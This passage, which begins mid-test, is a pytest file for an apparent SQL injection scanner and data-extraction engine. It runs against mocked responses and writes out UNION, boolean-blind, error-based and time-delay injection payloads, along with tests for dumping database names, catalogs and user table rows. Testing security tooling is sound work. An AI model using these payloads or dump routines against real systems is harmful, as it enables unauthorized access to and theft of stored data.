    from urllib.parse import parse_qs, unquote_plus, urlsplit

    url = "https://example.test/bookPerPub.php?pubid=6"
    database = "store"
    baseline_body = b"<html>publisher and books</html>"
    false_body = b"<html>empty</html>"

    def request(candidate):
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["pubid"][0])
        if "UNION" in payload.upper():
            return response(candidate, b"SQL error: different number of columns")
        if "(1=2)" in payload:
            return response(candidate, false_body)
        if "(1=1)" in payload:
            return response(candidate, baseline_body)
        if "LENGTH(DATABASE())" in payload:
            threshold = int(re.search(r"LENGTH\(DATABASE\(\)\)\)>(\d+)", payload).group(1))
            return response(candidate, baseline_body if len(database) > threshold else false_body)
        match = re.search(
            r"ASCII\(SUBSTRING\(DATABASE\(\),(\d+),1\)\)\)>(\d+)",
            payload,
        )
        if match:
            position, threshold = map(int, match.groups())
            return response(
                candidate,
                baseline_body if ord(database[position - 1]) > threshold else false_body,
            )
        below = re.search(
            r"ASCII\(SUBSTRING\(DATABASE\(\),(\d+),1\)\)<32",
            payload,
        )
        if below:
            position = int(below.group(1))
            return response(candidate, baseline_body if ord(database[position - 1]) < 32 else false_body)
        above = re.search(
            r"ASCII\(SUBSTRING\(DATABASE\(\),(\d+),1\)\)>126",
            payload,
        )
        if above:
            position = int(above.group(1))
            return response(candidate, baseline_body if ord(database[position - 1]) > 126 else false_body)
        if "' AND '1'='2" in payload:
            return response(candidate, false_body)
        if "' AND '1'='1" in payload:
            return response(candidate, baseline_body)
        return response(candidate, baseline_body)

    result = assess_get_parameter(
        url, "pubid", response(url, baseline_body), request, dbms="mysql"
    )

    assert result.report["union"] is None
    assert result.report["enumeration"]["attempted"] is True
    assert result.report["enumeration"]["confirmed"] is True
    assert result.report["enumeration"]["database_name"] == database
    assert any(
        '"technique":"boolean_blind_metadata"' in item.evidence_json
        for item in result.findings
    )
    boolean_channel = next(
        item for item in result.report["extraction_channels"]
        if item.get("channel") == "boolean"
    )
    assert boolean_channel["verification_evidence"] is True



def test_boolean_metadata_request_budget_stops_before_extra_network_request(monkeypatch):
    import swarm.engines.sql.engine as engine
    from urllib.parse import parse_qs, unquote_plus, urlsplit

    monkeypatch.setattr(engine, "MAX_BOOLEAN_METADATA_REQUESTS", 8)
    url = "https://example.test/bookPerPub.php?pubid=6"
    baseline_body = b"<html>publisher and books</html>"
    calls = []

    def request(candidate):
        calls.append(candidate)
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)[ "pubid"][0])
        if "(1=2)" in payload or "' AND '1'='2" in payload:
            return response(candidate, b"<html>empty</html>")
        if "(1=1)" in payload or "' AND '1'='1" in payload:
            return response(candidate, baseline_body)
        if "UNION" in payload.upper():
            return response(candidate, b"SQL error: different number of columns")
        return response(candidate, baseline_body)

    result = engine.assess_get_parameter(
        url, "pubid", response(url, baseline_body), request, dbms="mysql"
    )

    assert len(calls) <= 8 + 200  # earlier detection techniques run before metadata
    metadata = result.report["techniques"]["enumeration"]
    assert metadata["status"] == "inconclusive"
    assert metadata["boolean_metadata_request_budget"] == 8
    assert metadata["boolean_metadata_requests_used"] == 8
    assert "request budget exhausted" in metadata["failure_reason"]

def test_dual_query_endpoint_reports_union_negative_but_confirms_other_techniques():
    from urllib.parse import parse_qs, unquote_plus, urlsplit

    url = "https://example.test/bookPerPub.php?pubid=6"
    baseline_body = b"<html>publisher and books</html>"
    seen = []

    def request(candidate):
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["pubid"][0])
        seen.append(payload)
        if "SLEEP(2)" in payload:
            return response(candidate, baseline_body, duration=2200)
        if "UNION" in payload.upper():
            # The same parameter feeds two queries with different column
            # counts, so every UNION width fails in one of them.
            return response(
                candidate,
                b"Can't retrieve data The used SELECT statements have a different number of columns",
            )
        if "EXTRACTVALUE" in payload:
            return response(candidate, b"Can't retrieve data XPATH syntax error: '~SWARM_ERR_7F3A91'")
        if "(1=2)" in payload:
            return response(candidate, b"<html>empty</html>")
        if "(1=1)" in payload:
            return response(candidate, baseline_body)
        if "LENGTH(DATABASE())" in payload or "ASCII(SUBSTRING(DATABASE()" in payload:
            return response(candidate, b"unsupported boolean predicate")
        if "' AND '1'='2" in payload or " AND 1=2" in payload:
            return response(candidate, b"<html>empty</html>")
        return response(candidate, baseline_body)

    result = assess_get_parameter(
        url, "pubid", response(url, baseline_body), request, dbms="mysql"
    )
    assert any('"detection":"active_boolean_differential"' in item.evidence_json for item in result.findings)
    assert any('"detection":"active_time_delay"' in item.evidence_json for item in result.findings)
    assert not any('"detection":"active_union_marker"' in item.evidence_json for item in result.findings)
    assert result.report["union"] is None
    assert result.report["enumeration"]["attempted"] is True
    assert result.report["enumeration"]["confirmed"] is False
    assert "repeatable scalar metadata predicates" in result.report["enumeration"]["failure_reason"]
    assert result.report["techniques"]["union"]["status"] == "negative"
    assert result.report["final_status"] == "confirmed"
    assert not any("SWARM_VERSION:" in payload or "SWARM_SCHEMAS:" in payload for payload in seen)


def test_assessment_report_and_probe_callback_include_required_evidence_fields():
    url = "https://example.test/item?id=7"
    probes = []
    payloads = []

    def request(candidate):
        return response(candidate)

    result = assess_get_parameter(
        url, "id", response(url), request, dbms=None,
        payload_callback=lambda technique, payload, repetition, status:
            payloads.append((technique, payload, repetition, status)),
        probe_callback=probes.append,
    )
    report = result.report
    for field_name in (
        "method", "endpoint", "parameter", "context", "dbms", "dbms_confidence",
        "techniques_run", "techniques", "requests", "duration_ms", "union",
        "enumeration", "final_status", "confidence", "severity", "failure_reasons",
    ):
        assert field_name in report
    assert report["method"] == "GET"
    assert report["endpoint"] == "https://example.test/item"
    assert report["parameter"] == "id"
    assert report["context"] == "numeric"
    for technique in ("boolean", "error", "time", "union", "stacked", "inline", "enumeration"):
        item = report["techniques"][technique]
        assert item["status"] in {"confirmed", "inconclusive", "negative", "skipped"}
        for key in ("requests", "statuses", "response_bytes", "duration_ms", "failure_reason"):
            assert key in item
    assert report["requests"] == sum(
        item["requests"] for item in report["techniques"].values()
    )
    assert probes and payloads
    for probe in probes:
        assert probe["phase"] == "probe"
        assert isinstance(probe["technique"], str)
        assert 100 <= probe["status"] <= 599
        assert probe["response_bytes"] >= 0
        assert probe["duration_ms"] >= 0
        assert isinstance(probe["outcome"], str)
        assert isinstance(probe["failure_reason"], str)


def test_metadata_union_value_uses_false_predicate_in_all_mysql_contexts():
    from swarm.engines.sql.engine import _mysql_metadata_union_value, classify_parameter_context

    single = classify_parameter_context("q", "alice")
    numeric = classify_parameter_context("id", "7")
    double = classify_parameter_context("q", '"alice"')
    assert _mysql_metadata_union_value("alice", single, "'VERSION()'", 1) == (
        "alice' AND 1=2 UNION ALL SELECT 'VERSION()'-- "
    )
    assert _mysql_metadata_union_value("7", numeric, "'VERSION()'", 1, quote_style="numeric") == (
        "7 AND 1=2 UNION ALL SELECT 'VERSION()'-- "
    )
    assert _mysql_metadata_union_value("7", numeric, "'VERSION()'", 1, quote_style="double") == (
        '7" AND 1=2 UNION ALL SELECT \'VERSION()\'-- '
    )


def test_boolean_differential_normalizes_html_escaped_reflection():
    from html import escape
    from urllib.parse import parse_qs, unquote_plus, urlsplit

    url = "https://example.test/book.php?bookisbn=978-1-44937-075-6"
    selected = "978-1-44937-075-6"

    def request(candidate):
        value = unquote_plus(parse_qs(urlsplit(candidate).query)["bookisbn"][0])
        found = "AND '1'='2" not in value
        row = "<td>Book row</td>" if found else "<p>Empty book</p>"
        body = (
            f"<html>{row}<input value='{escape(value, quote=True)}'></html>"
        ).encode()
        return response(candidate, body)

    baseline = response(
        url,
        f"<html><td>Book row</td><input value='{selected}'></html>".encode(),
    )
    result = assess_get_parameter(url, "bookisbn", baseline, request, dbms=None)
    assert any(
        '"detection":"active_boolean_differential"' in item.evidence_json
        for item in result.findings
    )



def test_mysql_worker_union_verification_preserves_assessed_quote_style():
    from swarm.engines.sql.engine import _verify_mysql_union_columns

    url = "https://example.test/item?id=7"
    context = classify_parameter_context("id", "7")
    sent = []

    def request(candidate):
        from urllib.parse import parse_qs, unquote_plus, urlsplit
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["id"][0])
        sent.append(payload)
        body = b"SWARM_UCOL_04_7F3A91 SWARM_UCOL_05_7F3A91"
        return response(candidate, body)

    visible = _verify_mysql_union_columns(
        url, "id", "7", context, 8, request, lambda *_args: None,
        quote_style="single",
    )
    assert visible == (3, 4)
    assert len(sent) == 2
    assert all(value.startswith("7' AND 1=2 UNION ALL SELECT ") for value in sent)


def test_mysql_boolean_dump_extracts_selected_row_with_bounded_oracle():
    import re
    from urllib.parse import parse_qs, unquote_plus, urlsplit
    from swarm.engines.sql.engine import dump_mysql_table_data

    url = "https://example.test/item?id=7"
    baseline_body = b"<html>record found</html>"
    false_body = b"<html>no record</html>"
    calls = []

    def request(candidate):
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["id"][0])
        calls.append(payload)
        if payload.endswith(" AND 1=2"):
            return response(candidate, false_body)
        if payload.endswith(" AND 1=1"):
            return response(candidate, baseline_body)
        encoded = "1V416c696365" if "LIMIT 0,1" in payload else "0"
        length_match = re.search(r"LENGTH\(COALESCE\(\(.*?\),''\)\)>(\d+)", payload)
        if length_match:
            return response(candidate, baseline_body if len(encoded) > int(length_match.group(1)) else false_body)
        char_match = re.search(r"ASCII\(SUBSTRING\(.*?,(\d+),1\)\)+([<>])(\d+)", payload)
        if char_match:
            position, operator, threshold = char_match.groups()
            position, threshold = int(position), int(threshold)
            value = ord(encoded[position - 1]) if position <= len(encoded) else 0
            matched = value > threshold if operator == ">" else value < threshold
            return response(candidate, baseline_body if matched else false_body)
        below_match = re.search(r"ASCII\(SUBSTRING\(.*?,(\d+),1\)\)+>(\d+)", payload)
        if below_match:
            position = int(below_match.group(1))
            value = ord(encoded[position - 1]) if position <= len(encoded) else 0
            return response(candidate, baseline_body if value < 32 else false_body)
        above_match = re.search(r"ASCII\(SUBSTRING\(.*?,(\d+),1\)\)+>(\d+)", payload)
        if above_match:
            position = int(above_match.group(1))
            value = ord(encoded[position - 1]) if position <= len(encoded) else 0
            return response(candidate, baseline_body if value > 126 else false_body)
        return response(candidate, baseline_body)

    rows = dump_mysql_table_data(
        url, "id", request, database_name="store", table_name="users",
        columns=("username",), boolean_true_suffix=" AND 1=1",
        boolean_false_suffix=" AND 1=2", baseline=response(url, baseline_body),
        max_rows=10,
    )
    assert rows == (("Alice",),)
    assert len(calls) <= 32000
    assert any(
        "COALESCE((SELECT CONCAT('1',CONCAT(" in payload
        and "HEX(CAST(`username` AS BINARY))" in payload
        for payload in calls
    )


def test_boolean_current_database_detects_postgresql_without_error_fingerprint():
    import re
    from urllib.parse import parse_qs, unquote_plus, urlsplit
    from swarm.engines.sql.engine import enumerate_boolean_current_database

    url = "https://example.test/item?id=7"
    database = "kingdom_gourmet"
    baseline_body = b"<html>record found</html>"
    false_body = b"<html>no record</html>"

    def request(candidate):
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["id"][0])
        if payload.endswith(" AND CAST(1 AS INTEGER)=2"):
            return response(candidate, false_body)
        if payload.endswith(" AND CAST(1 AS INTEGER)=1"):
            return response(candidate, baseline_body)
        if "DATABASE()" in payload or "DB_NAME()" in payload or "SYS_CONTEXT(" in payload:
            return response(candidate, b"SQL syntax error")
        if "current_database()" not in payload:
            return response(candidate, b"SQL syntax error")
        length_match = re.search(r"LENGTH\(COALESCE\(\(.*?\),''\)\)(>=|<|>)(\d+)", payload)
        if length_match:
            op, threshold = length_match.group(1), int(length_match.group(2))
            length = len(database)
            result = length >= threshold if op == ">=" else length < threshold if op == "<" else length > threshold
            return response(candidate, baseline_body if result else false_body)
        range_match = re.search(
            r"ASCII\(SUBSTRING\(.*?,(\d+),1\)\)+<32.*OR.*"
            r"ASCII\(SUBSTRING\(.*?,(\d+),1\)\)+>126",
            payload,
        )
        if range_match:
            first, second = map(int, range_match.groups())
            code = ord(database[first - 1]) if first == second and first <= len(database) else 0
            return response(candidate, false_body if 32 <= code <= 126 else baseline_body)
        char_match = re.search(r"ASCII\(SUBSTRING\(.*?,(\d+),1\)\)+([<>])(\d+)", payload)
        if char_match:
            position, op, threshold = char_match.groups()
            code = ord(database[int(position) - 1]) if int(position) <= len(database) else 0
            result = code < int(threshold) if op == "<" else code > int(threshold)
            return response(candidate, baseline_body if result else false_body)
        return response(candidate, baseline_body)

    probe_events = []
    result = enumerate_boolean_current_database(
        url, "id", request, baseline=response(url, baseline_body),
        boolean_true_suffix=" AND CAST(1 AS INTEGER)=1",
        boolean_false_suffix=" AND CAST(1 AS INTEGER)=2",
        probe_callback=probe_events.append,
    )
    oracle_classes = {event.get("oracle_class") for event in probe_events}
    assert {"TRUE_CLASS", "FALSE_CLASS", "UNKNOWN_CLASS"} <= oracle_classes
    revalidation_classes = [
        event["oracle_class"] for event in probe_events
        if event.get("phase") == "oracle_revalidation"
    ]
    assert revalidation_classes[:4] == [
        "TRUE_CLASS", "TRUE_CLASS", "FALSE_CLASS", "FALSE_CLASS",
    ]
    assert all(event["technique"] == "enumeration" for event in probe_events)
    assert all(event["status"] == 200 for event in probe_events)
    assert result.database_name == database
    assert result.schemas == (database,)
    assert result.extraction_mode == "boolean-postgresql"



def test_boolean_current_database_rejects_nonrepeatable_metadata_predicate():
    from urllib.parse import parse_qs, unquote_plus, urlsplit
    from swarm.engines.sql.engine import enumerate_boolean_current_database

    url = "https://example.test/item?id=7"
    baseline_body = b"<html>record found</html>"
    false_body = b"<html>no record</html>"
    unstable_length_checks = 0

    def request(candidate):
        nonlocal unstable_length_checks
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["id"][0])

        if payload.endswith(" AND CAST(1 AS INTEGER)=1"):
            return response(candidate, baseline_body)
        if payload.endswith(" AND CAST(1 AS INTEGER)=2"):
            return response(candidate, false_body)

        # The MySQL expression is unsupported in this PostgreSQL fixture.
        if "DATABASE()" in payload:
            return response(candidate, b"SQL syntax error", status=500)

        if "current_database()" in payload and "LENGTH(" in payload and ">=0" in payload:
            unstable_length_checks += 1
            # The same metadata predicate deliberately changes class on its
            # second execution. A non-repeatable oracle must abort extraction.
            return response(
                candidate,
                baseline_body if unstable_length_checks == 1 else false_body,
            )

        if "current_database()" in payload:
            return response(candidate, false_body)
        return response(candidate, b"SQL syntax error", status=500)

    with pytest.raises(ValueError, match="repeatable Boolean verification"):
        enumerate_boolean_current_database(
            url, "id", request, baseline=response(url, baseline_body),
            boolean_true_suffix=" AND CAST(1 AS INTEGER)=1",
            boolean_false_suffix=" AND CAST(1 AS INTEGER)=2",
        )

    assert unstable_length_checks == 2



def test_assessment_identifies_postgresql_and_extracts_current_database_from_boolean_oracle():
    import re
    from urllib.parse import parse_qs, unquote_plus, urlsplit

    url = "https://example.test/item?id=7"
    database = "kingdom_gourmet"
    baseline_body = b"<html>record found</html>"
    false_body = b"<html>no record</html>"

    def request(candidate):
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["id"][0])
        if payload.endswith(" AND 1=2"):
            return response(candidate, false_body)
        if payload.endswith(" AND 1=1"):
            return response(candidate, baseline_body)
        if "DATABASE()" in payload or "DB_NAME()" in payload or "SYS_CONTEXT(" in payload:
            return response(candidate, b"SQL syntax error", status=500)
        if "current_database()" not in payload:
            return response(candidate, b"SQL syntax error", status=500)

        length_match = re.search(
            r"LENGTH\(COALESCE\(\(.*?\),''\)\)(>=|<|>)(\d+)", payload
        )
        if length_match:
            operator, threshold_text = length_match.groups()
            threshold = int(threshold_text)
            actual = len(database)
            matched = (
                actual >= threshold if operator == ">=" else
                actual < threshold if operator == "<" else
                actual > threshold
            )
            return response(candidate, baseline_body if matched else false_body)

        range_match = re.search(
            r"ASCII\(SUBSTRING\((?:COALESCE\(\(.*?\),''\)|\(.*?\)),(\d+),1\)\)<32 OR "
            r"ASCII\(SUBSTRING\((?:COALESCE\(\(.*?\),''\)|\(.*?\)),(\d+),1\)\)>126",
            payload,
        )
        if range_match:
            first, second = map(int, range_match.groups())
            actual = ord(database[first - 1]) if first == second and first <= len(database) else 0
            return response(candidate, false_body if 32 <= actual <= 126 else baseline_body)
        char_match = re.search(
            r"ASCII\(SUBSTRING\((?:COALESCE\(\(.*?\),''\)|\(.*?\)),(\d+),1\)\)(<|>)(\d+)",
            payload,
        )
        if char_match:
            position, operator, threshold_text = char_match.groups()
            actual = ord(database[int(position) - 1]) if int(position) <= len(database) else 0
            threshold = int(threshold_text)
            matched = actual < threshold if operator == "<" else actual > threshold
            return response(candidate, baseline_body if matched else false_body)
        return response(candidate, baseline_body)

    probe_events = []
    result = assess_get_parameter(
        url, "id", response(url, baseline_body), request, dbms=None,
        probe_callback=probe_events.append,
    )

    oracle_classes = {
        event.get("oracle_class") for event in probe_events
        if event.get("technique") == "enumeration"
    }
    assert {"TRUE_CLASS", "FALSE_CLASS", "UNKNOWN_CLASS"} <= oracle_classes
    assert result.fingerprint == "postgresql"
    assert result.fingerprint_confidence == "identified"
    assert result.report["enumeration"]["attempted"] is True
    assert result.report["enumeration"]["confirmed"] is True
    assert result.report["enumeration"]["database_name"] == database
    assert result.report["techniques"]["enumeration"]["status"] == "confirmed"




@pytest.mark.parametrize(
    ("operation", "database_name", "schema_name", "table_name", "expected_field"),
    [
        ("databases", "", "", "", "schemas"),
        ("schemas", "swarm_lab", "", "", "schemas"),
        ("tables", "swarm_lab", "public", "", "tables"),
        ("columns", "swarm_lab", "public", "articles", "columns"),
    ],
)
def test_postgresql_catalog_enumerator_uses_adapter_expressions_and_strict_decoders(
    monkeypatch, operation, database_name, schema_name, table_name, expected_field,
):
    from swarm.engines.sql import engine as sql_engine

    values = {
        "databases": "".join(f"{256+len(name.encode('utf-8')):03x}{name.encode('utf-8').hex()}" for name in ("postgres", "swarm_lab")),
        "schemas": "".join(f"{256+len(name.encode('utf-8')):03x}{name.encode('utf-8').hex()}" for name in ("public", "audit")),
        "tables": "".join(f"{256+len(name.encode('utf-8')):03x}{name.encode('utf-8').hex()}" for name in ("articles", "audit_log")),
        "columns": ",".join(
            f"{name.encode('utf-8').hex()}:{kind}"
            for name, kind in (("id", "bigint"), ("title", "text"))
        ),
    }
    expressions = []
    scalar_alphabets = []
    scalar_range_flags = []
    scalar_coalesce_flags = []
    verification_predicates = []

    def fake_generic(url, parameter, selected, context, request, report, baseline,
                     true_suffix, false_suffix, *, request_budget=1200):
        def predicate(predicate_expression):
            verification_predicates.append(predicate_expression)
            return True

        def scalar(
            expression, max_length, length_function, substring_function,
            *, character_alphabet=None, verify_printable_range=True,
            coalesce_expression=True,
        ):
            expressions.append(expression)
            scalar_alphabets.append(character_alphabet)
            scalar_range_flags.append(verify_printable_range)
            scalar_coalesce_flags.append(coalesce_expression)
            if "FROM pg_database" in expression:
                return values["databases"]
            if "FROM pg_namespace" in expression:
                return values["schemas"]
            if "FROM pg_tables" in expression:
                return values["tables"]
            if "pg_attribute" in expression:
                return values["columns"]
            raise AssertionError(f"Unexpected PostgreSQL catalog expression: {expression}")

        return predicate, scalar

    monkeypatch.setattr(sql_engine, "_generic_boolean_scalar_extractor", fake_generic)
    url = "http://127.0.0.1/item.php?id=1"
    result = sql_engine.enumerate_postgresql_metadata(
        url, "id", lambda candidate: pytest.fail("mock scalar extractor must own test requests"),
        operation=operation, baseline=response(url, b"record"),
        boolean_true_suffix="' AND '1'='1",
        boolean_false_suffix="' AND '1'='2",
        database_name=database_name, schema_name=schema_name, table_name=table_name,
    )

    assert result.extraction_mode == "boolean-postgresql"
    # The optimized path extracts the scalar once, then verifies the exact
    # recovered value through the Boolean oracle rather than repeating all
    # length and per-character binary-search requests.
    assert len(expressions) == 1
    expected_alphabet = (
        "0123456789abcdef" if operation in {"databases", "schemas", "tables"}
        else None
    )
    assert scalar_alphabets == [expected_alphabet]
    assert scalar_range_flags == [False]
    assert scalar_coalesce_flags == [operation == "columns"]
    # Non-database operations first verify that the requested database is the
    # current connection database, then verify the recovered catalog scalar.
    expected_predicates = 1 if operation == "databases" else 2
    assert len(verification_predicates) == expected_predicates
    assert expressions[0] in verification_predicates[-1]
    if expected_field == "columns":
        assert result.columns == (("id", "bigint"), ("title", "text"))
    else:
        assert getattr(result, expected_field) == (
            ("postgres", "swarm_lab") if operation == "databases"
            else ("audit", "public") if operation == "schemas"
            else ("articles", "audit_log")
        )


def test_postgresql_catalog_enumerator_refuses_non_current_database(monkeypatch):
    from swarm.engines.sql import engine as sql_engine

    def fake_generic(*args, **kwargs):
        return (lambda predicate: False), (lambda *args: pytest.fail("catalog extraction must not run"))

    monkeypatch.setattr(sql_engine, "_generic_boolean_scalar_extractor", fake_generic)
    url = "http://127.0.0.1/item.php?id=1"
    with pytest.raises(ValueError, match="not the application's current PostgreSQL database"):
        sql_engine.enumerate_postgresql_metadata(
            url, "id", lambda candidate: response(candidate), operation="schemas",
            baseline=response(url, b"record"),
            boolean_true_suffix="' AND '1'='1",
            boolean_false_suffix="' AND '1'='2",
            database_name="another_database",
        )

def test_assessment_does_not_create_metadata_finding_when_boolean_extraction_is_nonrepeatable():
    import json
    from collections import defaultdict
    from urllib.parse import parse_qs, unquote_plus, urlsplit

    url = "https://example.test/item?id=7"
    baseline_body = b"<html>record found</html>"
    false_body = b"<html>no record</html>"
    predicate_counts = defaultdict(int)

    def request(candidate):
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["id"][0])
        if payload.endswith(" AND 1=2"):
            return response(candidate, false_body)
        if payload.endswith(" AND 1=1"):
            return response(candidate, baseline_body)
        if "DATABASE()" in payload or "DB_NAME()" in payload or "SYS_CONTEXT(" in payload:
            return response(candidate, b"SQL syntax error", status=500)
        if "current_database()" in payload:
            # Deliberately make each repeated metadata predicate disagree.
            # The assessment must retain the SQLi finding but reject metadata.
            predicate_counts[payload] += 1
            return response(
                candidate,
                baseline_body if predicate_counts[payload] % 2 else false_body,
            )
        return response(candidate, b"SQL syntax error", status=500)

    result = assess_get_parameter(
        url, "id", response(url, baseline_body), request, dbms=None
    )

    assert any(
        json.loads(finding.evidence_json).get("detection") == "active_boolean_differential"
        for finding in result.findings
    )
    assert not any(
        json.loads(finding.evidence_json).get("detection") == "dbms_database_metadata"
        for finding in result.findings
    )
    assert result.report["enumeration"]["confirmed"] is False
    assert result.report["enumeration"]["database_name"] is None

def test_boolean_metadata_profile_probe_propagates_transport_abort():
    from swarm.engines.sql.engine import enumerate_boolean_current_database

    url = "https://example.test/item?id=7"

    def blocked_request(_candidate):
        raise RuntimeError("HTTP 403 blocked")

    with pytest.raises(RuntimeError, match="HTTP 403 blocked"):
        enumerate_boolean_current_database(
            url, "id", blocked_request, baseline=response(url),
            boolean_true_suffix=" AND 1=1",
            boolean_false_suffix=" AND 1=2",
        )


def test_mysql_dump_marker_extraction_handles_html_split_markers():
    from swarm.engines.sql.engine import _mysql_dump_result_value

    url = "https://example.test/item?id=7"
    observation = response(
        url,
        b"<div>SWARM_ </div><span> DUMP_BEGIN: 416c </span>"
        b"<b>696365</b><i>: SWARM_DUMP_ </i><em>END</em>",
    )
    assert _mysql_dump_result_value(observation, "7' UNION SELECT marker") == "416c696365"


def test_mysql_dump_marker_extraction_accepts_identical_duplicate_template_rendering():
    from swarm.engines.sql.engine import _mysql_dump_result_value

    url = "https://example.test/item?id=7"
    observation = response(
        url,
        b"<main>SWARM_DUMP_BEGIN:V61646d696e:SWARM_DUMP_END</main>"
        b"<aside>SWARM_DUMP_BEGIN:V61646d696e:SWARM_DUMP_END</aside>",
    )
    assert _mysql_dump_result_value(observation, "7' UNION SELECT marker") == "V61646d696e"


def test_mysql_dump_marker_extraction_rejects_conflicting_duplicate_results():
    from swarm.engines.sql.engine import _mysql_dump_result_value

    url = "https://example.test/item?id=7"
    observation = response(
        url,
        b"<main>SWARM_DUMP_BEGIN:V61646d696e:SWARM_DUMP_END</main>"
        b"<aside>SWARM_DUMP_BEGIN:V61626f62:SWARM_DUMP_END</aside>",
    )
    assert _mysql_dump_result_value(observation, "7' UNION SELECT marker") is None


def test_mysql_boolean_dump_reports_unknown_response_class_without_guessing():
    from urllib.parse import parse_qs, unquote_plus, urlsplit
    from swarm.engines.sql.engine import dump_mysql_table_data

    url = "https://example.test/item?id=7"
    baseline_body = b"<html>record found</html>"
    false_body = b"<html>no record</html>"
    blocked_body = b"<html>request rejected</html>"

    def request(candidate):
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["id"][0])
        if "LENGTH(" in payload or "ASCII(" in payload:
            return response(candidate, blocked_body)
        if payload.endswith(" AND 1=2"):
            return response(candidate, false_body)
        return response(candidate, baseline_body)

    with pytest.raises(ValueError, match="outside both verified TRUE/FALSE classes"):
        dump_mysql_table_data(
            url, "id", request, database_name="store", table_name="users",
            columns=("username",), boolean_true_suffix=" AND 1=1",
            boolean_false_suffix=" AND 1=2", baseline=response(url, baseline_body),
        )



def test_boolean_oracle_rejects_true_class_that_does_not_match_baseline():
    from urllib.parse import parse_qs, unquote_plus, urlsplit
    from swarm.engines.sql.engine import assess_get_parameter

    url = "https://example.test/item?id=7"
    baseline = response(url, b"<html>baseline template</html>")
    true_body = b"<html>different stable true-looking template</html>"
    false_body = b"<html>empty result branch</html>"

    def request(candidate):
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["id"][0])
        if payload.endswith(" AND 1=1"):
            return response(candidate, true_body)
        if payload.endswith(" AND 1=2"):
            return response(candidate, false_body)
        return response(candidate, baseline.body)

    result = assess_get_parameter(url, "id", baseline, request)
    assert not any(
        '"detection":"active_boolean_differential"' in finding.evidence_json
        for finding in result.findings
    )


def test_mysql_error_database_channel_repeats_and_decodes_only_current_database():
    from urllib.parse import parse_qs, unquote_plus, urlsplit
    from swarm.engines.sql.engine import enumerate_mysql_error_database

    url = "https://example.test/item?id=7"
    database_hex = "73746f7265"
    calls = []

    def request(candidate):
        calls.append(candidate)
        return response(
            candidate,
            f"XPATH syntax error: '~SWARM_ERR_BEGIN:{database_hex}:SWARM_ERR_END'".encode(),
        )

    result = enumerate_mysql_error_database(
        url, "id", request, baseline=response(url, b"<html>record</html>"),
    )
    assert result.database_name == "store"
    assert result.schemas == ("store",)
    assert result.tables == ()
    assert result.columns == ()
    assert result.extraction_mode == "error-mysql"
    assert len(calls) == 2



def test_mysql_union_dump_supports_more_than_five_selected_columns():
    from urllib.parse import parse_qs, unquote_plus, urlsplit
    from swarm.engines.sql.engine import dump_mysql_table_data

    url = "https://example.test/item?id=7"
    columns = tuple(f"field_{index}" for index in range(6))
    encoded = ":".join("V" + f"value_{index}".encode().hex() for index in range(6))

    def request(candidate):
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["id"][0])
        if "SWARM_UCOL_02_7F3A91" in payload:
            return response(candidate, b"SWARM_UCOL_02_7F3A91")
        if "SWARM_DUMP_BEGIN" in payload:
            return response(candidate, f"SWARM_DUMP_BEGIN:{encoded}:SWARM_DUMP_END".encode())
        return response(candidate)

    rows = dump_mysql_table_data(
        url, "id", request, database_name="lab", table_name="content",
        columns=columns, union_columns=2, max_rows=1,
    )
    assert rows == (tuple(f"value_{index}" for index in range(6)),)


def test_mysql_union_dump_marker_failure_reports_safe_diagnostics():
    from urllib.parse import parse_qs, unquote_plus, urlsplit
    from swarm.engines.sql.engine import dump_mysql_table_data

    url = "https://example.test/item?id=7"

    def request(candidate):
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["id"][0])
        if "SWARM_UCOL_02_7F3A91" in payload:
            return response(candidate, b"SWARM_UCOL_02_7F3A91")
        return response(candidate, b"<html>normal page, no result marker</html>")

    with pytest.raises(
        ValueError,
        match=r"start markers=0, end markers=0, database error text=no",
    ):
        dump_mysql_table_data(
            url, "id", request, database_name="lab", table_name="content",
            columns=("title", "body"), union_columns=2, max_rows=1,
        )



def test_mysql_dump_decodes_values_containing_separator_and_binary_bytes():
    from urllib.parse import parse_qs, unquote_plus, urlsplit
    from swarm.engines.sql.engine import dump_mysql_table_data

    url = "https://example.test/item?id=7"
    raw_fields = (b"left\x1fright", b"\xff\x00binary")
    encoded = ":".join("V" + field.hex() for field in raw_fields)

    def request(candidate):
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["id"][0])
        if "SWARM_UCOL_02_7F3A91" in payload:
            return response(candidate, b"SWARM_UCOL_02_7F3A91")
        if "SWARM_DUMP_BEGIN" in payload:
            return response(candidate, f"SWARM_DUMP_BEGIN:{encoded}:SWARM_DUMP_END".encode())
        return response(candidate)

    rows = dump_mysql_table_data(
        url, "id", request, database_name="lab", table_name="content",
        columns=("body", "blob_data"), union_columns=2, max_rows=1,
    )
    assert rows == (("left\x1fright", "0xFF0062696E617279"),)


def test_mysql_dump_preserves_null_and_empty_column_values():
    from swarm.engines.sql.engine import _decode_mysql_dump_fields

    assert _decode_mysql_dump_fields("N:V", 2) == ("[NULL]", "")



def test_mysql_dump_accepts_large_text_field_within_safety_limit():
    from swarm.engines.sql.engine import _decode_mysql_dump_fields

    raw = ("news-body-" * 900).encode("utf-8")
    encoded = "V" + raw.hex()
    decoded = _decode_mysql_dump_fields(encoded, 1)
    assert decoded == (raw.decode("utf-8"),)



def test_postgresql_boolean_dump_preserves_null_text_and_bytea(monkeypatch):
    from swarm.engines.sql import engine as sql_engine

    endpoint = "https://example.test/item?id=1"
    baseline = response(endpoint, b"<html>record</html>")
    seen = []

    def fake_extractor(*args, **kwargs):
        def predicate(_expression):
            return True

        def scalar(expression, max_length, length_function, substring_function):
            seen.append(expression)
            if "SELECT 'R'" in expression:
                return "R" if "OFFSET 0" in expression else ""
            if '"id"' in expression:
                return "V31"
            if '"username"' in expression:
                return "V616c696365"
            if '"display_name"' in expression:
                return "N"
            if '"avatar"' in expression:
                return "B00FF"
            raise AssertionError(expression)
        return predicate, scalar

    monkeypatch.setattr(sql_engine, "_generic_boolean_scalar_extractor", fake_extractor)
